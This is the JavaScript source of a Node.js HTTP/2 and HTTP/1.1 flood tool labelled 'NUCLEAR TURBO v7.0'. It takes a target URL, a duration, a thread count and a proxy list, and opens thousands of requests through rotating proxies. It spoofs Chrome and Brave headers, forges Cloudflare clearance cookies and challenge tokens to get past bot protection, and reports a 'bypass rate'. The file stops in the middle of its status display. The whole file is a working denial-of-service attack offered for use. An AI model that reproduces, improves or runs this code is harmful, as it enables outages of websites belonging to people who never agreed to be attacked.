const net = require('net');
const tls = require('tls');
const HPACK = require('hpack');
const cluster = require('cluster');
const colors = require('colors');
const fs = require('fs');
const os = require('os');
const crypto = require('crypto');
const { exec } = require('child_process');

if (tls.DEFAULT_ECDH_CURVE) tls.DEFAULT_ECDH_CURVE = 'auto';

const ignoreNames = ['RequestError', 'StatusCodeError', 'CaptchaError', 'CloudflareError', 'ParseError', 'ParserError', 'TimeoutError', 'JSONError', 'URLError', 'InvalidURL', 'ProxyError'];
const ignoreCodes = ['SELF_SIGNED_CERT_IN_CHAIN', 'ECONNRESET', 'ERR_ASSERTION', 'ECONNREFUSED', 'EPIPE', 'EHOSTUNREACH', 'ETIMEDOUT', 'ESOCKETTIMEDOUT', 'EPROTO', 'EAI_AGAIN', 'EHOSTDOWN', 'ENETRESET', 'ENETUNREACH', 'ENONET', 'ENOTCONN', 'ENOTFOUND', 'EAI_NODATA', 'EAI_NONAME', 'EADDRNOTAVAIL', 'EAFNOSUPPORT', 'EALREADY', 'EBADF', 'ECONNABORTED', 'EDESTADDRREQ', 'EDQUOT', 'EFAULT', 'EHOSTUNREACH', 'EIDRM', 'EILSEQ', 'EINPROGRESS', 'EINTR', 'EINVAL', 'EIO', 'EISCONN', 'EMFILE', 'EMLINK', 'EMSGSIZE', 'ENAMETOOLONG', 'ENETDOWN', 'ENOBUFS', 'ENODEV', 'ENOENT', 'ENOMEM', 'ENOPROTOOPT', 'ENOSPC', 'ENOSYS', 'ENOTDIR', 'ENOTEMPTY', 'ENOTSOCK', 'EOPNOTSUPP', 'EPERM', 'EPIPE', 'EPROTONOSUPPORT', 'ERANGE', 'EROFS', 'ESHUTDOWN', 'ESPIPE', 'ESRCH', 'ETIME', 'ETXTBSY', 'EXDEV', 'UNKNOWN', 'DEPTH_ZERO_SELF_SIGNED_CERT', 'UNABLE_TO_VERIFY_LEAF_SIGNATURE', 'CERT_HAS_EXPIRED', 'CERT_NOT_YET_VALID', 'ERR_SOCKET_BAD_PORT'];

require("events").EventEmitter.defaultMaxListeners = Number.MAX_VALUE;

process
  .setMaxListeners(0)
  .on('uncaughtException', e => { if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false; })
  .on('unhandledRejection', e => { if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false; })
  .on('warning', e => { if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false; })
  .on("SIGHUP", () => 1).on("SIGCHILD", () => 1);

const statusesQ = [];
let statuses = {};
let isFull = process.argv.includes('--full');

let custom_table = 4194304;
let custom_window = 536870912;
let custom_header = 33554432;
let custom_update = 268435456;
let timer = 0;
let proxyIndex = 0;
let deadProxies = new Set();
const proxyFilePath = (() => { const idx = process.argv.indexOf('--proxy'); return idx !== -1 ? process.argv[idx+1] : null; })() || (() => { 
  if (process.argv[7]) return process.argv[7];
  return null;
})();
let isReloading = false;

const timestamp = Date.now();
const timestampString = timestamp.toString().substring(0, 10);
const PREFACE = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";

const reqmethod = process.argv[2];
const target = process.argv[3];
const time = process.argv[4];
const threads = process.argv[5];
const ratelimit = process.argv[6];
const proxyfile = process.argv[7];
const queryIndex = process.argv.indexOf('--query');
const query = queryIndex !== -1 && queryIndex + 1 < process.argv.length ? process.argv[queryIndex + 1] : undefined;
const bfmFlagIndex = process.argv.indexOf('--bfm');
const bfmFlag = bfmFlagIndex !== -1 && bfmFlagIndex + 1 < process.argv.length ? process.argv[bfmFlagIndex + 1] : undefined;
const delayIndex = process.argv.indexOf('--delay');
const delay = delayIndex !== -1 && delayIndex + 1 < process.argv.length ? parseInt(process.argv[delayIndex + 1]) : 0;
const cookieIndex = process.argv.indexOf('--cookie');
const cookieValue = cookieIndex !== -1 && cookieIndex + 1 < process.argv.length ? process.argv[cookieIndex + 1] : undefined;
const refererIndex = process.argv.indexOf('--referer');
const refererValue = refererIndex !== -1 && refererIndex + 1 < process.argv.length ? process.argv[refererIndex + 1] : undefined;
const postdataIndex = process.argv.indexOf('--postdata');
const postdata = postdataIndex !== -1 && postdataIndex + 1 < process.argv.length ? process.argv[postdataIndex + 1] : undefined;
const randrateIndex = process.argv.indexOf('--randrate');
const randrate = randrateIndex !== -1 && randrateIndex + 1 < process.argv.length ? process.argv[randrateIndex + 1] : undefined;
const customHeadersIndex = process.argv.indexOf('--header');
const customHeaders = customHeadersIndex !== -1 && customHeadersIndex + 1 < process.argv.length ? process.argv[customHeadersIndex + 1] : undefined;
const customIPindex = process.argv.indexOf('--ip');
const customIP = customIPindex !== -1 && customIPindex + 1 < process.argv.length ? process.argv[customIPindex + 1] : undefined;
const customUAindex = process.argv.indexOf('--useragent');
const customUA = customUAindex !== -1 && customUAindex + 1 < process.argv.length ? process.argv[customUAindex + 1] : undefined;
const forceHttpIndex = process.argv.indexOf('--http');
const useLegitHeaders = process.argv.includes('--legit');
const forceHttp = forceHttpIndex !== -1 && forceHttpIndex + 1 < process.argv.length ? process.argv[forceHttpIndex + 1] == "mix" ? undefined : parseInt(process.argv[forceHttpIndex + 1]) : "2";
const debugMode = process.argv.includes('--debug') && forceHttp != 1;

const tlsConnectionsPerWorker = (() => {
  const totalMemGB = os.totalmem() / 1024 / 1024 / 1024;
  let conns = Math.min(150, Math.floor(totalMemGB * 2));
  if (conns < 50) conns = 50;
  const idx = process.argv.indexOf('--tls-connections');
  if (idx !== -1 && idx + 1 < process.argv.length) {
    const val = parseInt(process.argv[idx + 1]);
    if (!isNaN(val)) conns = Math.min(val, 300);
  }
  return conns;
})();

if (!reqmethod || !target || !time || !threads || !ratelimit || !proxyfile) {
  console.clear();
  console.error(`
╔══════════════════════════════════════════════════════════════╗
║   ⚡ HTTP/2 RAPID FLOOD - NUCLEAR TURBO v7.0               ║
║   📅 [ 21/08/2026 ] ⚡ NUCLEAR TURBO EDITION               ║
║   👤 Owner: @atuan                                         ║
╚══════════════════════════════════════════════════════════════╝

🚀 Usage:
  Syntax: node ${process.argv[1]} <GET/POST> <target> <time> <threads> <ratelimit> <proxy>
  Example: node ${process.argv[1]} GET "https://target.com" 120 16 90 proxy.txt --debug --http 2 --full --legit --query 3 --cookie %RAND%
`);
  process.exit(1);
}

let hcookie = '';
const url = new URL(target);

function parseProxyString(proxyStr) {
  if (!proxyStr) return null;
  const parts = proxyStr.split(':');
  if (parts.length === 4) {
    const host = parts[0];
    const port = parseInt(parts[1]);
    const username = parts[2];
    const password = parts[3];
    if (!isNaN(port)) {
      return { host, port, username, password, key: host + ':' + port };
    }
  } else if (parts.length === 2) {
    const host = parts[0];
    const port = parseInt(parts[1]);
    if (!isNaN(port)) {
      return { host, port, username: null, password: null, key: host + ':' + port };
    }
  }
  return null;
}

const rawProxyLines = fs.readFileSync(proxyfile, 'utf8').replace(/\r/g, '').split('\n').filter(p => p.trim());
const proxyObjects = rawProxyLines.map(line => parseProxyString(line)).filter(p => p !== null);
const proxy = rawProxyLines;

if (!['GET', 'POST', 'HEAD', 'OPTIONS'].includes(reqmethod)) { console.error('Error request method only GET/POST/HEAD/OPTIONS'); process.exit(1); }
if (!target.startsWith('https://') && !target.startsWith('http://')) { console.error('Error protocol can only https:// or http://'); process.exit(1); }
if (isNaN(time) || time <= 0 || time > 86400) { console.error('Error time can not high 86400'); process.exit(1); }
if (isNaN(threads) || threads <= 0 || threads > 1024) { console.error('Error threads can not high 1024'); process.exit(1); }

if (bfmFlag && bfmFlag.toLowerCase() === 'true') {
  hcookie = `cf_clearance=${randstr(22)}_${randstr(1)}.${randstr(3)}.${randstr(14)}-${timestampString}-1.0-${randstr(6)}+${randstr(80)}=`;
}
if (cookieValue) {
  if (cookieValue === '%RAND%') {
    hcookie = hcookie ? `${hcookie}; ${ememmmmmemmeme(6, 6)}` : ememmmmmemmeme(6, 6);
  } else {
    hcookie = hcookie ? `${hcookie}; ${cookieValue}` : cookieValue;
  }
}

function encodeFrame(streamId, type, payload = "", flags = 0) {
  let frame = Buffer.alloc(9);
  frame.writeUInt32BE(payload.length << 8 | type, 0);
  frame.writeUInt8(flags, 4);
  frame.writeUInt32BE(streamId, 5);
  if (payload.length > 0) frame = Buffer.concat([frame, payload]);
  return frame;
}

function decodeFrame(data) {
  const lengthAndType = data.readUInt32BE(0);
  const length = lengthAndType >> 8;
  const type = lengthAndType & 0xFF;
  const flags = data.readUint8(4);
  const streamId = data.readUInt32BE(5);
  const offset = flags & 0x20 ? 5 : 0;
  let payload = Buffer.alloc(0);
  if (length > 0) {
    payload = data.subarray(9 + offset, 9 + offset + length);
    if (payload.length + offset != length) return null;
  }
  return { streamId, length, type, flags, payload };
}

function encodeSettings(settings) {
  const data = Buffer.alloc(6 * settings.length);
  for (let i = 0; i < settings.length; i++) {
    data.writeUInt16BE(settings[i][0], i * 6);
    data.writeUInt32BE(settings[i][1], i * 6 + 2);
  }
  return data;
}

function encodeRstStream(streamId, type, flags) {
  const frameHeader = Buffer.alloc(9);
  frameHeader.writeUInt32BE(4, 0);
  frameHeader.writeUInt8(type, 4);
  frameHeader.writeUInt8(flags, 5);
  frameHeader.writeUInt32BE(streamId, 5);
  const statusCode = Buffer.alloc(4).fill(0);
  return Buffer.concat([frameHeader, statusCode]);
}

function randstr(length) {
  const characters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
  let result = "";
  for (let i = 0; i < length; i++) result += characters.charAt(Math.floor(Math.random() * characters.length));
  return result;
}

function randstrr(length) {
  const characters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._-";
  let result = "";
  for (let i = 0; i < length; i++) result += characters.charAt(Math.floor(Math.random() * characters.length));
  return result;
}

function generateRandomString(minLength, maxLength) {
  const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
  let result = '';
  for (let i = 0; i < length; i++) result += characters.charAt(Math.floor(Math.random() * characters.length));
  return result;
}

function ememmmmmemmeme(minLength, maxLength) {
  const characters = 'abcdefghijklmnopqrstuvwxyz';
  const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
  let result = '';
  for (let i = 0; i < length; i++) result += characters.charAt(Math.floor(Math.random() * characters.length));
  return result;
}

function getRandomInt(min, max) { return Math.floor(Math.random() * (max - min + 1)) + min; }

function reloadProxies() {
  if (isReloading) return;
  isReloading = true;
  try {
    const raw = fs.readFileSync(proxyFilePath || proxyfile, 'utf8').replace(/\r/g, '').split('\n').filter(p => p.trim());
    const newObjs = raw.map(line => parseProxyString(line)).filter(p => p !== null);
    if (newObjs.length === 0) {
      console.error('Không có proxy hợp lệ sau khi reload.');
      return;
    }
    proxyObjects.length = 0;
    proxyObjects.push(...newObjs);
    deadProxies.clear();
    proxyIndex = 0;
    console.log(`[RELOAD] Đã tải lại ${proxyObjects.length} proxy.`);
  } catch (e) {
    console.error('Lỗi reload proxy:', e.message);
  } finally {
    isReloading = false;
  }
}

function getNextProxy() {
  if (proxyObjects.length === 0) {
    reloadProxies();
    if (proxyObjects.length === 0) return null;
  }
  const aliveCount = proxyObjects.length - deadProxies.size;
  const alivePercent = (aliveCount / proxyObjects.length) * 100;
  if (alivePercent < 80) {
    reloadProxies();
  }
  let attempts = 0;
  while (attempts < proxyObjects.length) {
    const idx = proxyIndex % proxyObjects.length;
    proxyIndex++;
    const p = proxyObjects[idx];
    if (p && !deadProxies.has(p.key)) {
      return p;
    }
    attempts++;
  }
  reloadProxies();
  for (let i = 0; i < proxyObjects.length; i++) {
    const p = proxyObjects[i];
    if (p && !deadProxies.has(p.key)) {
      proxyIndex = i + 1;
      return p;
    }
  }
  return null;
}

function markProxyDead(proxyObj) {
  if (proxyObj && proxyObj.key) deadProxies.add(proxyObj.key);
}

function buildRequest() {
  const browserVersion = getRandomInt(120, 125);
  const fwfw = ['Google Chrome', 'Brave'];
  const wfwf = fwfw[Math.floor(Math.random() * fwfw.length)];
  let brandValue;
  if (browserVersion === 120) brandValue = `"Not_A Brand";v="8", "Chromium";v="${browserVersion}", "${wfwf}";v="${browserVersion}"`;
  else if (browserVersion === 121) brandValue = `"Not A(Brand";v="99", "${wfwf}";v="${browserVersion}", "Chromium";v="${browserVersion}"`;
  else if (browserVersion === 122) brandValue = `"Chromium";v="${browserVersion}", "Not(A:Brand";v="24", "${wfwf}";v="${browserVersion}"`;
  else if (browserVersion === 123) brandValue = `"${wfwf}";v="${browserVersion}", "Not:A-Brand";v="8", "Chromium";v="${browserVersion}"`;
  else if (browserVersion === 124) brandValue = `"${wfwf}";v="${browserVersion}", "Not-A.Brand";v="99", "Chromium";v="${browserVersion}"`;
  else if (browserVersion === 125) brandValue = `"${wfwf}";v="${browserVersion}", "Not A(Brand";v="24", "Chromium";v="${browserVersion}"`;

  const isBrave = wfwf === 'Brave';
  const acceptHeaderValue = isBrave ? 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8' : 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7';
  const langValue = isBrave ? 'en-US,en;q=0.6' : 'en-US,en;q=0.7';
  const userAgent = customUA || `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${browserVersion}.0.0.0 Safari/537.36`;
  const secChUa = `${brandValue}`;
  const currentRefererValue = refererValue === 'rand' ? 'https://' + ememmmmmemmeme(6, 6) + ".net" : refererValue;
  let mysor = '\r\n', mysor1 = '\r\n';
  if (hcookie || currentRefererValue) { mysor = '\r\n'; mysor1 = ''; } else { mysor = ''; mysor1 = '\r\n'; }

  let headers = `${reqmethod} ${url.pathname} HTTP/1.1\r\n` +
    `Accept: ${acceptHeaderValue}\r\n` +
    'Accept-Encoding: gzip, deflate, br\r\n' +
    `Accept-Language: ${langValue}\r\n` +
    'Cache-Control: max-age=0\r\n' +
    'Connection: Keep-Alive\r\n' +
    `Host: ${url.hostname}\r\n` +
    'Sec-Fetch-Dest: document\r\n' +
    'Sec-Fetch-Mode: navigate\r\n' +
    'Sec-Fetch-Site: none\r\n' +
    'Sec-Fetch-User: ?1\r\n' +
    'Upgrade-Insecure-Requests: 1\r\n' +
    `User-Agent: ${userAgent}\r\n` +
    `sec-ch-ua: ${secChUa}\r\n` +
    'sec-ch-ua-mobile: ?0\r\n' +
    'sec-ch-ua-platform: "Windows"\r\n' + mysor1;
  if (hcookie) headers += `Cookie: ${hcookie}\r\n`;
  if (currentRefererValue) headers += `Referer: ${currentRefererValue}\r\n` + mysor;
  return Buffer.from(headers, 'binary');
}

const http1Payload = Buffer.concat(new Array(1).fill(buildRequest()));

let activeConns = 0;
const maxConns = tlsConnectionsPerWorker;

function spawnConnection() {
  if (activeConns >= maxConns) {
    setTimeout(spawnConnection, 100);
    return;
  }
  activeConns++;
  go();
}

function go() {
  let proxyObj = customIP ? parseProxyString(customIP) : getNextProxy();
  if (!proxyObj) {
    activeConns--;
    setTimeout(spawnConnection, 500);
    return;
  }
  const { host: proxyHost, port: proxyPort, username, password, key } = proxyObj;
  if (!proxyPort || isNaN(proxyPort)) {
    markProxyDead(proxyObj);
    activeConns--;
    setTimeout(spawnConnection, 10);
    return;
  }

  let tlsSocket;
  const netSocket = net.connect(Number(proxyPort), proxyHost, () => {
    netSocket.once('data', (data) => {
      const response = data.toString();
      if (!response.includes('200')) {
        netSocket.destroy();
        markProxyDead(proxyObj);
        activeConns--;
        setTimeout(spawnConnection, 10);
        return;
      }
      tlsSocket = tls.connect({
        socket: netSocket,
        ALPNProtocols: forceHttp === 1 ? ['http/1.1'] : forceHttp === 2 ? ['h2'] : forceHttp === undefined ? Math.random() >= 0.5 ? ['h2'] : ['http/1.1'] : ['h2', 'http/1.1'],
        servername: url.host,
        ciphers: 'TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256',
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384',
        secureOptions: crypto.constants.SSL_OP_NO_RENEGOTIATION | crypto.constants.SSL_OP_NO_TICKET | crypto.constants.SSL_OP_NO_SSLv2 | crypto.constants.SSL_OP_NO_SSLv3 | crypto.constants.SSL_OP_NO_COMPRESSION | crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION | crypto.constants.SSL_OP_TLSEXT_PADDING | crypto.constants.SSL_OP_ALL,
        secure: true,
        minVersion: 'TLSv1.2',
        maxVersion: 'TLSv1.3',
        rejectUnauthorized: false,
        honorCipherOrder: true,
        sessionTimeout: 600
      }, () => {
        if (!tlsSocket.alpnProtocol || tlsSocket.alpnProtocol == 'http/1.1') {
          if (forceHttp == 2) {
            tlsSocket.end(() => { tlsSocket.destroy(); markProxyDead(proxyObj); activeConns--; setTimeout(spawnConnection, 10); });
            return;
          }
          function doWrite() {
            if (tlsSocket.destroyed) {
              activeConns--;
              setTimeout(spawnConnection, 10);
              return;
            }
            tlsSocket.write(http1Payload, (err) => {
              if (!err) {
                setTimeout(doWrite, isFull ? 0 : 50);
              } else {
                tlsSocket.end(() => { tlsSocket.destroy(); markProxyDead(proxyObj); activeConns--; setTimeout(spawnConnection, 10); });
              }
            });
          }
          doWrite();
          tlsSocket.on('error', () => {
            tlsSocket.end(() => { tlsSocket.destroy(); markProxyDead(proxyObj); activeConns--; setTimeout(spawnConnection, 10); });
          });
          return;
        }
        if (forceHttp == 1) {
          tlsSocket.end(() => { tlsSocket.destroy(); markProxyDead(proxyObj); activeConns--; setTimeout(spawnConnection, 10); });
          return;
        }

        let streamId = 1;
        let data = Buffer.alloc(0);
        let hpack = new HPACK();
        hpack.setTableSize(4096);
        const updateWindow = Buffer.alloc(4);
        updateWindow.writeUInt32BE(custom_update, 0);
        const frames = [
          Buffer.from(PREFACE, 'binary'),
          encodeFrame(0, 4, encodeSettings([
            [1, custom_header],
            [2, 0],
            [4, custom_window],
            [6, custom_table]
          ])),
          encodeFrame(0, 8, updateWindow)
        ];
        let goawayReceived = false;
        let requestCount = 0;
        const MAX_REQUESTS_PER_CONN = 5000;

        tlsSocket.on('data', (eventData) => {
          data = Buffer.concat([data, eventData]);
          while (data.length >= 9) {
            const frame = decodeFrame(data);
            if (frame != null) {
              data = data.subarray(frame.length + 9);
              if (frame.type == 4 && frame.flags == 0) {
                tlsSocket.write(encodeFrame(0, 4, "", 1));
              }
              // === XỬ LÝ STATUS CODE ===
              if (frame.type == 1) {
                try {
                  const headers = hpack.decode(frame.payload);
                  const statusHeader = headers.find(x => x[0] == ':status');
                  if (statusHeader) {
                    const code = statusHeader[1];
                    if (debugMode) {
                      if (!statuses[code]) statuses[code] = 0;
                      statuses[code]++;
                    }
                    // Xử lý 403, 429, 503 → đánh dấu proxy chết và đóng kết nối
                    if (code === '403' || code === '429' || code === '503') {
                      markProxyDead(proxyObj);
                      tlsSocket.end(() => { tlsSocket.destroy(); activeConns--; setTimeout(spawnConnection, 10); });
                      return;
                    }
                  }
                } catch (e) { /* bỏ qua lỗi giải mã */ }
              }
              if (frame.type == 7) {
                goawayReceived = true;
                if (debugMode) { if (!statuses["GOAWAY"]) statuses["GOAWAY"] = 0; statuses["GOAWAY"]++; }
                const rstFrames = [];
                for (let i = 1; i <= streamId; i += 2) {
                  rstFrames.push(encodeRstStream(i, 3, 0));
                }
                if (rstFrames.length > 0) tlsSocket.write(Buffer.concat(rstFrames));
                setImmediate(() => {
                  tlsSocket.end(() => { tlsSocket.destroy(); activeConns--; setTimeout(spawnConnection, 10); });
                });
                return;
              }
              if (frame.type == 5) { streamId += 2; continue; }
            } else break;
          }
        });

        tlsSocket.write(Buffer.concat(frames));

        function doWrite() {
          if (tlsSocket.destroyed || goawayReceived) {
            activeConns--;
            setTimeout(spawnConnection, 10);
            return;
          }
          if (requestCount >= MAX_REQUESTS_PER_CONN) {
            tlsSocket.end(() => { tlsSocket.destroy(); activeConns--; setTimeout(spawnConnection, 10); });
            return;
          }

          const requests = [];
          const customHeadersArray = [];
          if (customHeaders) {
            const customHeadersList = customHeaders.split('#');
            for (const header of customHeadersList) {
              const [name, value] = header.split(':');
              if (name && value) customHeadersArray.push({ [name.trim().toLowerCase()]: value.trim() });
            }
          }

          let currentRate = ratelimit;
          if (randrate !== undefined) currentRate = getRandomInt(1, parseInt(randrate));

          const batchSize = isFull ? Math.min(currentRate, 5000) : Math.min(currentRate, 2000);

          // ===== PHẦN TẠO HEADERS (giữ nguyên) =====
          for (let i = 0; i < batchSize; i++) {
            const browserVersion = getRandomInt(120, 125);
            const fwfw = ['Google Chrome', 'Brave'];
            const wfwf = fwfw[Math.floor(Math.random() * fwfw.length)];
            const ref = ["same-site", "same-origin", "cross-site"];
            const ref1 = ref[Math.floor(Math.random() * ref.length)];

            let brandValue;
            if (browserVersion === 120) brandValue = `\"Not_A Brand\";v=\"8\", \"Chromium\";v=\"${browserVersion}\", \"${wfwf}\";v=\"${browserVersion}\"`;
            else if (browserVersion === 121) brandValue = `\"Not A(Brand\";v=\"99\", \"${wfwf}\";v=\"${browserVersion}\", \"Chromium\";v=\"${browserVersion}\"`;
            else if (browserVersion === 122) brandValue = `\"Chromium\";v=\"${browserVersion}\", \"Not(A:Brand\";v=\"24\", \"${wfwf}\";v=\"${browserVersion}\"`;
            else if (browserVersion === 123) brandValue = `\"${wfwf}\";v=\"${browserVersion}\", \"Not:A-Brand\";v=\"8\", \"Chromium\";v=\"${browserVersion}\"`;
            else if (browserVersion === 124) brandValue = `\"${wfwf}\";v=\"${browserVersion}\", \"Not-A.Brand\";v=\"99\", \"Chromium\";v=\"${browserVersion}\"`;
            else if (browserVersion === 125) brandValue = `\"${wfwf}\";v=\"${browserVersion}\", \"Not A(Brand\";v=\"24\", \"Chromium\";v=\"${browserVersion}\"`;

            const isBrave = wfwf === 'Brave';
            const acceptHeaderValue = isBrave ? 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8' : 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7';
            const langValue = isBrave ? 'en-US,en;q=0.9' : 'en-US,en;q=0.7';
            const secGpcValue = isBrave ? "1" : undefined;
            const userAgent = customUA || `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${browserVersion}.0.0.0 Safari/537.36`;
            const secChUa = `${brandValue}`;
            const currentRefererValue = refererValue === 'rand' ? 'https://' + ememmmmmemmeme(6, 6) + ".net" : refererValue;

            const headers = Object.entries({
              ":method": reqmethod,
              ":authority": url.hostname,
              ":scheme": "https",
              ":path": query ? handleQuery(query) : url.pathname + (postdata ? `?${postdata}` : ""),
            }).concat(Object.entries({
              ...(Math.random() < 0.4 && { "cache-control": "max-age=0" }),
              ...(reqmethod === "POST" && { "content-length": "0" }),
              "sec-ch-ua": secChUa,
              "sec-ch-ua-mobile": "?0",
              "sec-ch-ua-platform": `\"Windows\"`,
              "upgrade-insecure-requests": "1",
              "user-agent": userAgent,
              "accept": acceptHeaderValue,
              ...(secGpcValue && { "sec-gpc": secGpcValue }),
              ...(Math.random() < 0.5 && { "sec-fetch-site": currentRefererValue ? ref1 : "none" }),
              ...(Math.random() < 0.5 && { "sec-fetch-mode": "navigate" }),
              ...(Math.random() < 0.5 && { "sec-fetch-user": "?1" }),
              ...(Math.random() < 0.5 && { "sec-fetch-dest": "document" }),
              "accept-encoding": "gzip, deflate, br, zstd",
              "accept-language": langValue,
              ...(hcookie && { "cookie": hcookie }),
              ...(currentRefererValue && { "referer": currentRefererValue }),
              ...customHeadersArray.reduce((acc, header) => ({ ...acc, ...header }), {})
            }).filter(a => a[1] != null));

            const headers3 = Object.entries({
              ":method": reqmethod,
              ":authority": url.hostname,
              ":scheme": "https",
              ":path": query ? handleQuery(query) : url.pathname + (postdata ? `?${postdata}` : ""),
            }).concat(Object.entries({
              ...(Math.random() < 0.4 && { "cache-control": "max-age=0" }),
              ...(reqmethod === "POST" && { "content-length": "0" }),
              "sec-ch-ua": secChUa,
              "sec-ch-ua-mobile": "?0",
              "sec-ch-ua-platform": `\"Windows\"`,
              "upgrade-insecure-requests": "1",
              "user-agent": userAgent,
              "accept": acceptHeaderValue,
              ...(secGpcValue && { "sec-gpc": secGpcValue }),
              "sec-fetch-site": currentRefererValue ? ref1 : "none",
              "sec-fetch-mode": "navigate",
              "sec-fetch-user": "?1",
              "sec-fetch-dest": "document",
              "accept-encoding": "gzip, deflate, br, zstd",
              "accept-language": langValue,
              ...(hcookie && { "cookie": hcookie }),
              ...(currentRefererValue && { "referer": currentRefererValue }),
              ...customHeadersArray.reduce((acc, header) => ({ ...acc, ...header }), {})
            }).filter(a => a[1] != null));

            const combinedHeaders = useLegitHeaders ? headers3 : headers;
            function handleQuery(query) {
              if (query === '1') return url.pathname + '?__cf_chl_rt_tk=' + randstrr(30) + '_' + randstrr(12) + '-' + timestampString + '-0-' + 'gaNy' + randstrr(8);
              else if (query === '2') return url.pathname + '?' + generateRandomString(6, 7) + '&' + generateRandomString(6, 7);
              else if (query === '3') return url.pathname + '?q=' + generateRandomString(6, 7) + '&' + generateRandomString(6, 7);
              else return url.pathname;
            }

            const packed = Buffer.concat([Buffer.from([0x80, 0, 0, 0, 0xFF]), hpack.encode(combinedHeaders)]);
            requests.push(encodeFrame(streamId, 1, packed, 0x25));
            streamId += 2;
            if (streamId > 65535) streamId = 1;
          }

          tlsSocket.write(Buffer.concat(requests), (err) => {
            if (!err) {
              requestCount += batchSize;
              const nextDelay = isFull ? 0 : Math.max(0, 1000 / (currentRate * 20));
              if (nextDelay <= 5) setImmediate(doWrite);
              else setTimeout(doWrite, nextDelay);
            } else {
              tlsSocket.end(() => { tlsSocket.destroy(); markProxyDead(proxyObj); activeConns--; setTimeout(spawnConnection, 10); });
            }
          });
        }
        doWrite();
      }).on('error', () => {
        tlsSocket.destroy();
        markProxyDead(proxyObj);
        activeConns--;
        setTimeout(spawnConnection, 10);
      });
    });

    let connectHeader = `CONNECT ${url.host}:443 HTTP/1.1\r\nHost: ${url.host}:443\r\nProxy-Connection: Keep-Alive\r\n`;
    if (username && password) {
      const auth = Buffer.from(`${username}:${password}`).toString('base64');
      connectHeader += `Proxy-Authorization: Basic ${auth}\r\n`;
    }
    connectHeader += `\r\n`;
    netSocket.write(connectHeader);
  }).once('error', () => {
    markProxyDead(proxyObj);
    activeConns--;
    setTimeout(spawnConnection, 10);
  }).once('close', () => {
    if (tlsSocket) {
      tlsSocket.end(() => { tlsSocket.destroy(); activeConns--; setTimeout(spawnConnection, 10); });
    } else {
      activeConns--;
      setTimeout(spawnConnection, 10);
    }
  });
  netSocket.setTimeout(12000, () => {
    netSocket.destroy();
    markProxyDead(proxyObj);
    activeConns--;
    setTimeout(spawnConnection, 10);
  });
}

function TCP_CHANGES_SERVER() {
  const congestionControlOptions = ['cubic', 'reno', 'bbr', 'dctcp', 'hybla'];
  const congestionControl = congestionControlOptions[Math.floor(Math.random() * congestionControlOptions.length)];
  exec(`sudo sysctl -w net.ipv4.tcp_congestion_control=${congestionControl} net.ipv4.tcp_sack=1 net.ipv4.tcp_window_scaling=1 net.ipv4.tcp_timestamps=1 net.ipv4.tcp_fastopen=3`, () => {});
}

setInterval(() => timer++, 1000);
setInterval(() => {
  if (timer <= 10) {
    custom_header += 8; custom_window += 8; custom_table += 8; custom_update += 8;
  } else {
    custom_table = 4194304; custom_window = 536870912; custom_header = 33554432; custom_update = 268435456;
    timer = 0;
  }
}, 10000);

if (cluster.isMaster) {
  const workers = {};
  const numWorkers = Math.min(threads, os.cpus().length * 32);
  Array.from({ length: numWorkers }, (_, i) => cluster.fork({ core: i % os.cpus().length }));
  console.log(`⚡ ULTIMATE Attack v6.1 (NUCLEAR TURBO) Started - NO PROXY LOG ⚡`.bold.rainbow);
  console.log(`🔥 Workers: ${numWorkers} | Proxies: ${proxyObjects.length} | Rate: ${ratelimit} req/s 🔥`.yellow);

  cluster.on('exit', (worker) => { cluster.fork({ core: worker.id % os.cpus().length }); });
  cluster.on('message', (worker, message) => { workers[worker.id] = [worker, message]; });

  if (debugMode) {
    setInterval(() => {
      let statuses = {};
      let total = 0;
      for (let w in workers) {
        if (workers[w] && workers[w][0] && workers[w][0].state == 'online') {
          for (let st of workers[w][1] || []) {
            for (let code in st) {
              if (statuses[code] == null) statuses[code] = 0;
              statuses[code] += st[code];
              total += st[code];
            }
          }
        }
      }
      const sortedStatuses = Object.entries(statuses).sort((a, b) => b[1] - a[1]);
      const totalMem = os.totalmem(), freeMem = os.freemem(), usedMemPercent = ((totalMem - freeMem) / totalMem * 100).toFixed(2);
      const successCodes = ['200','201','202','204'];
      const blockCodes = ['403','429','503','GOAWAY'];
      const successCount = successCodes.reduce((s, c) => s + (statuses[c]||0), 0);
      const bypassRate = total > 0 ? ((successCount / total) * 100).toFixed(1) : '0.0';
      
      console.clear();
      console.log(`\n${'⚡ ATTACK STATUS ⚡'.bold.rainbow}`);
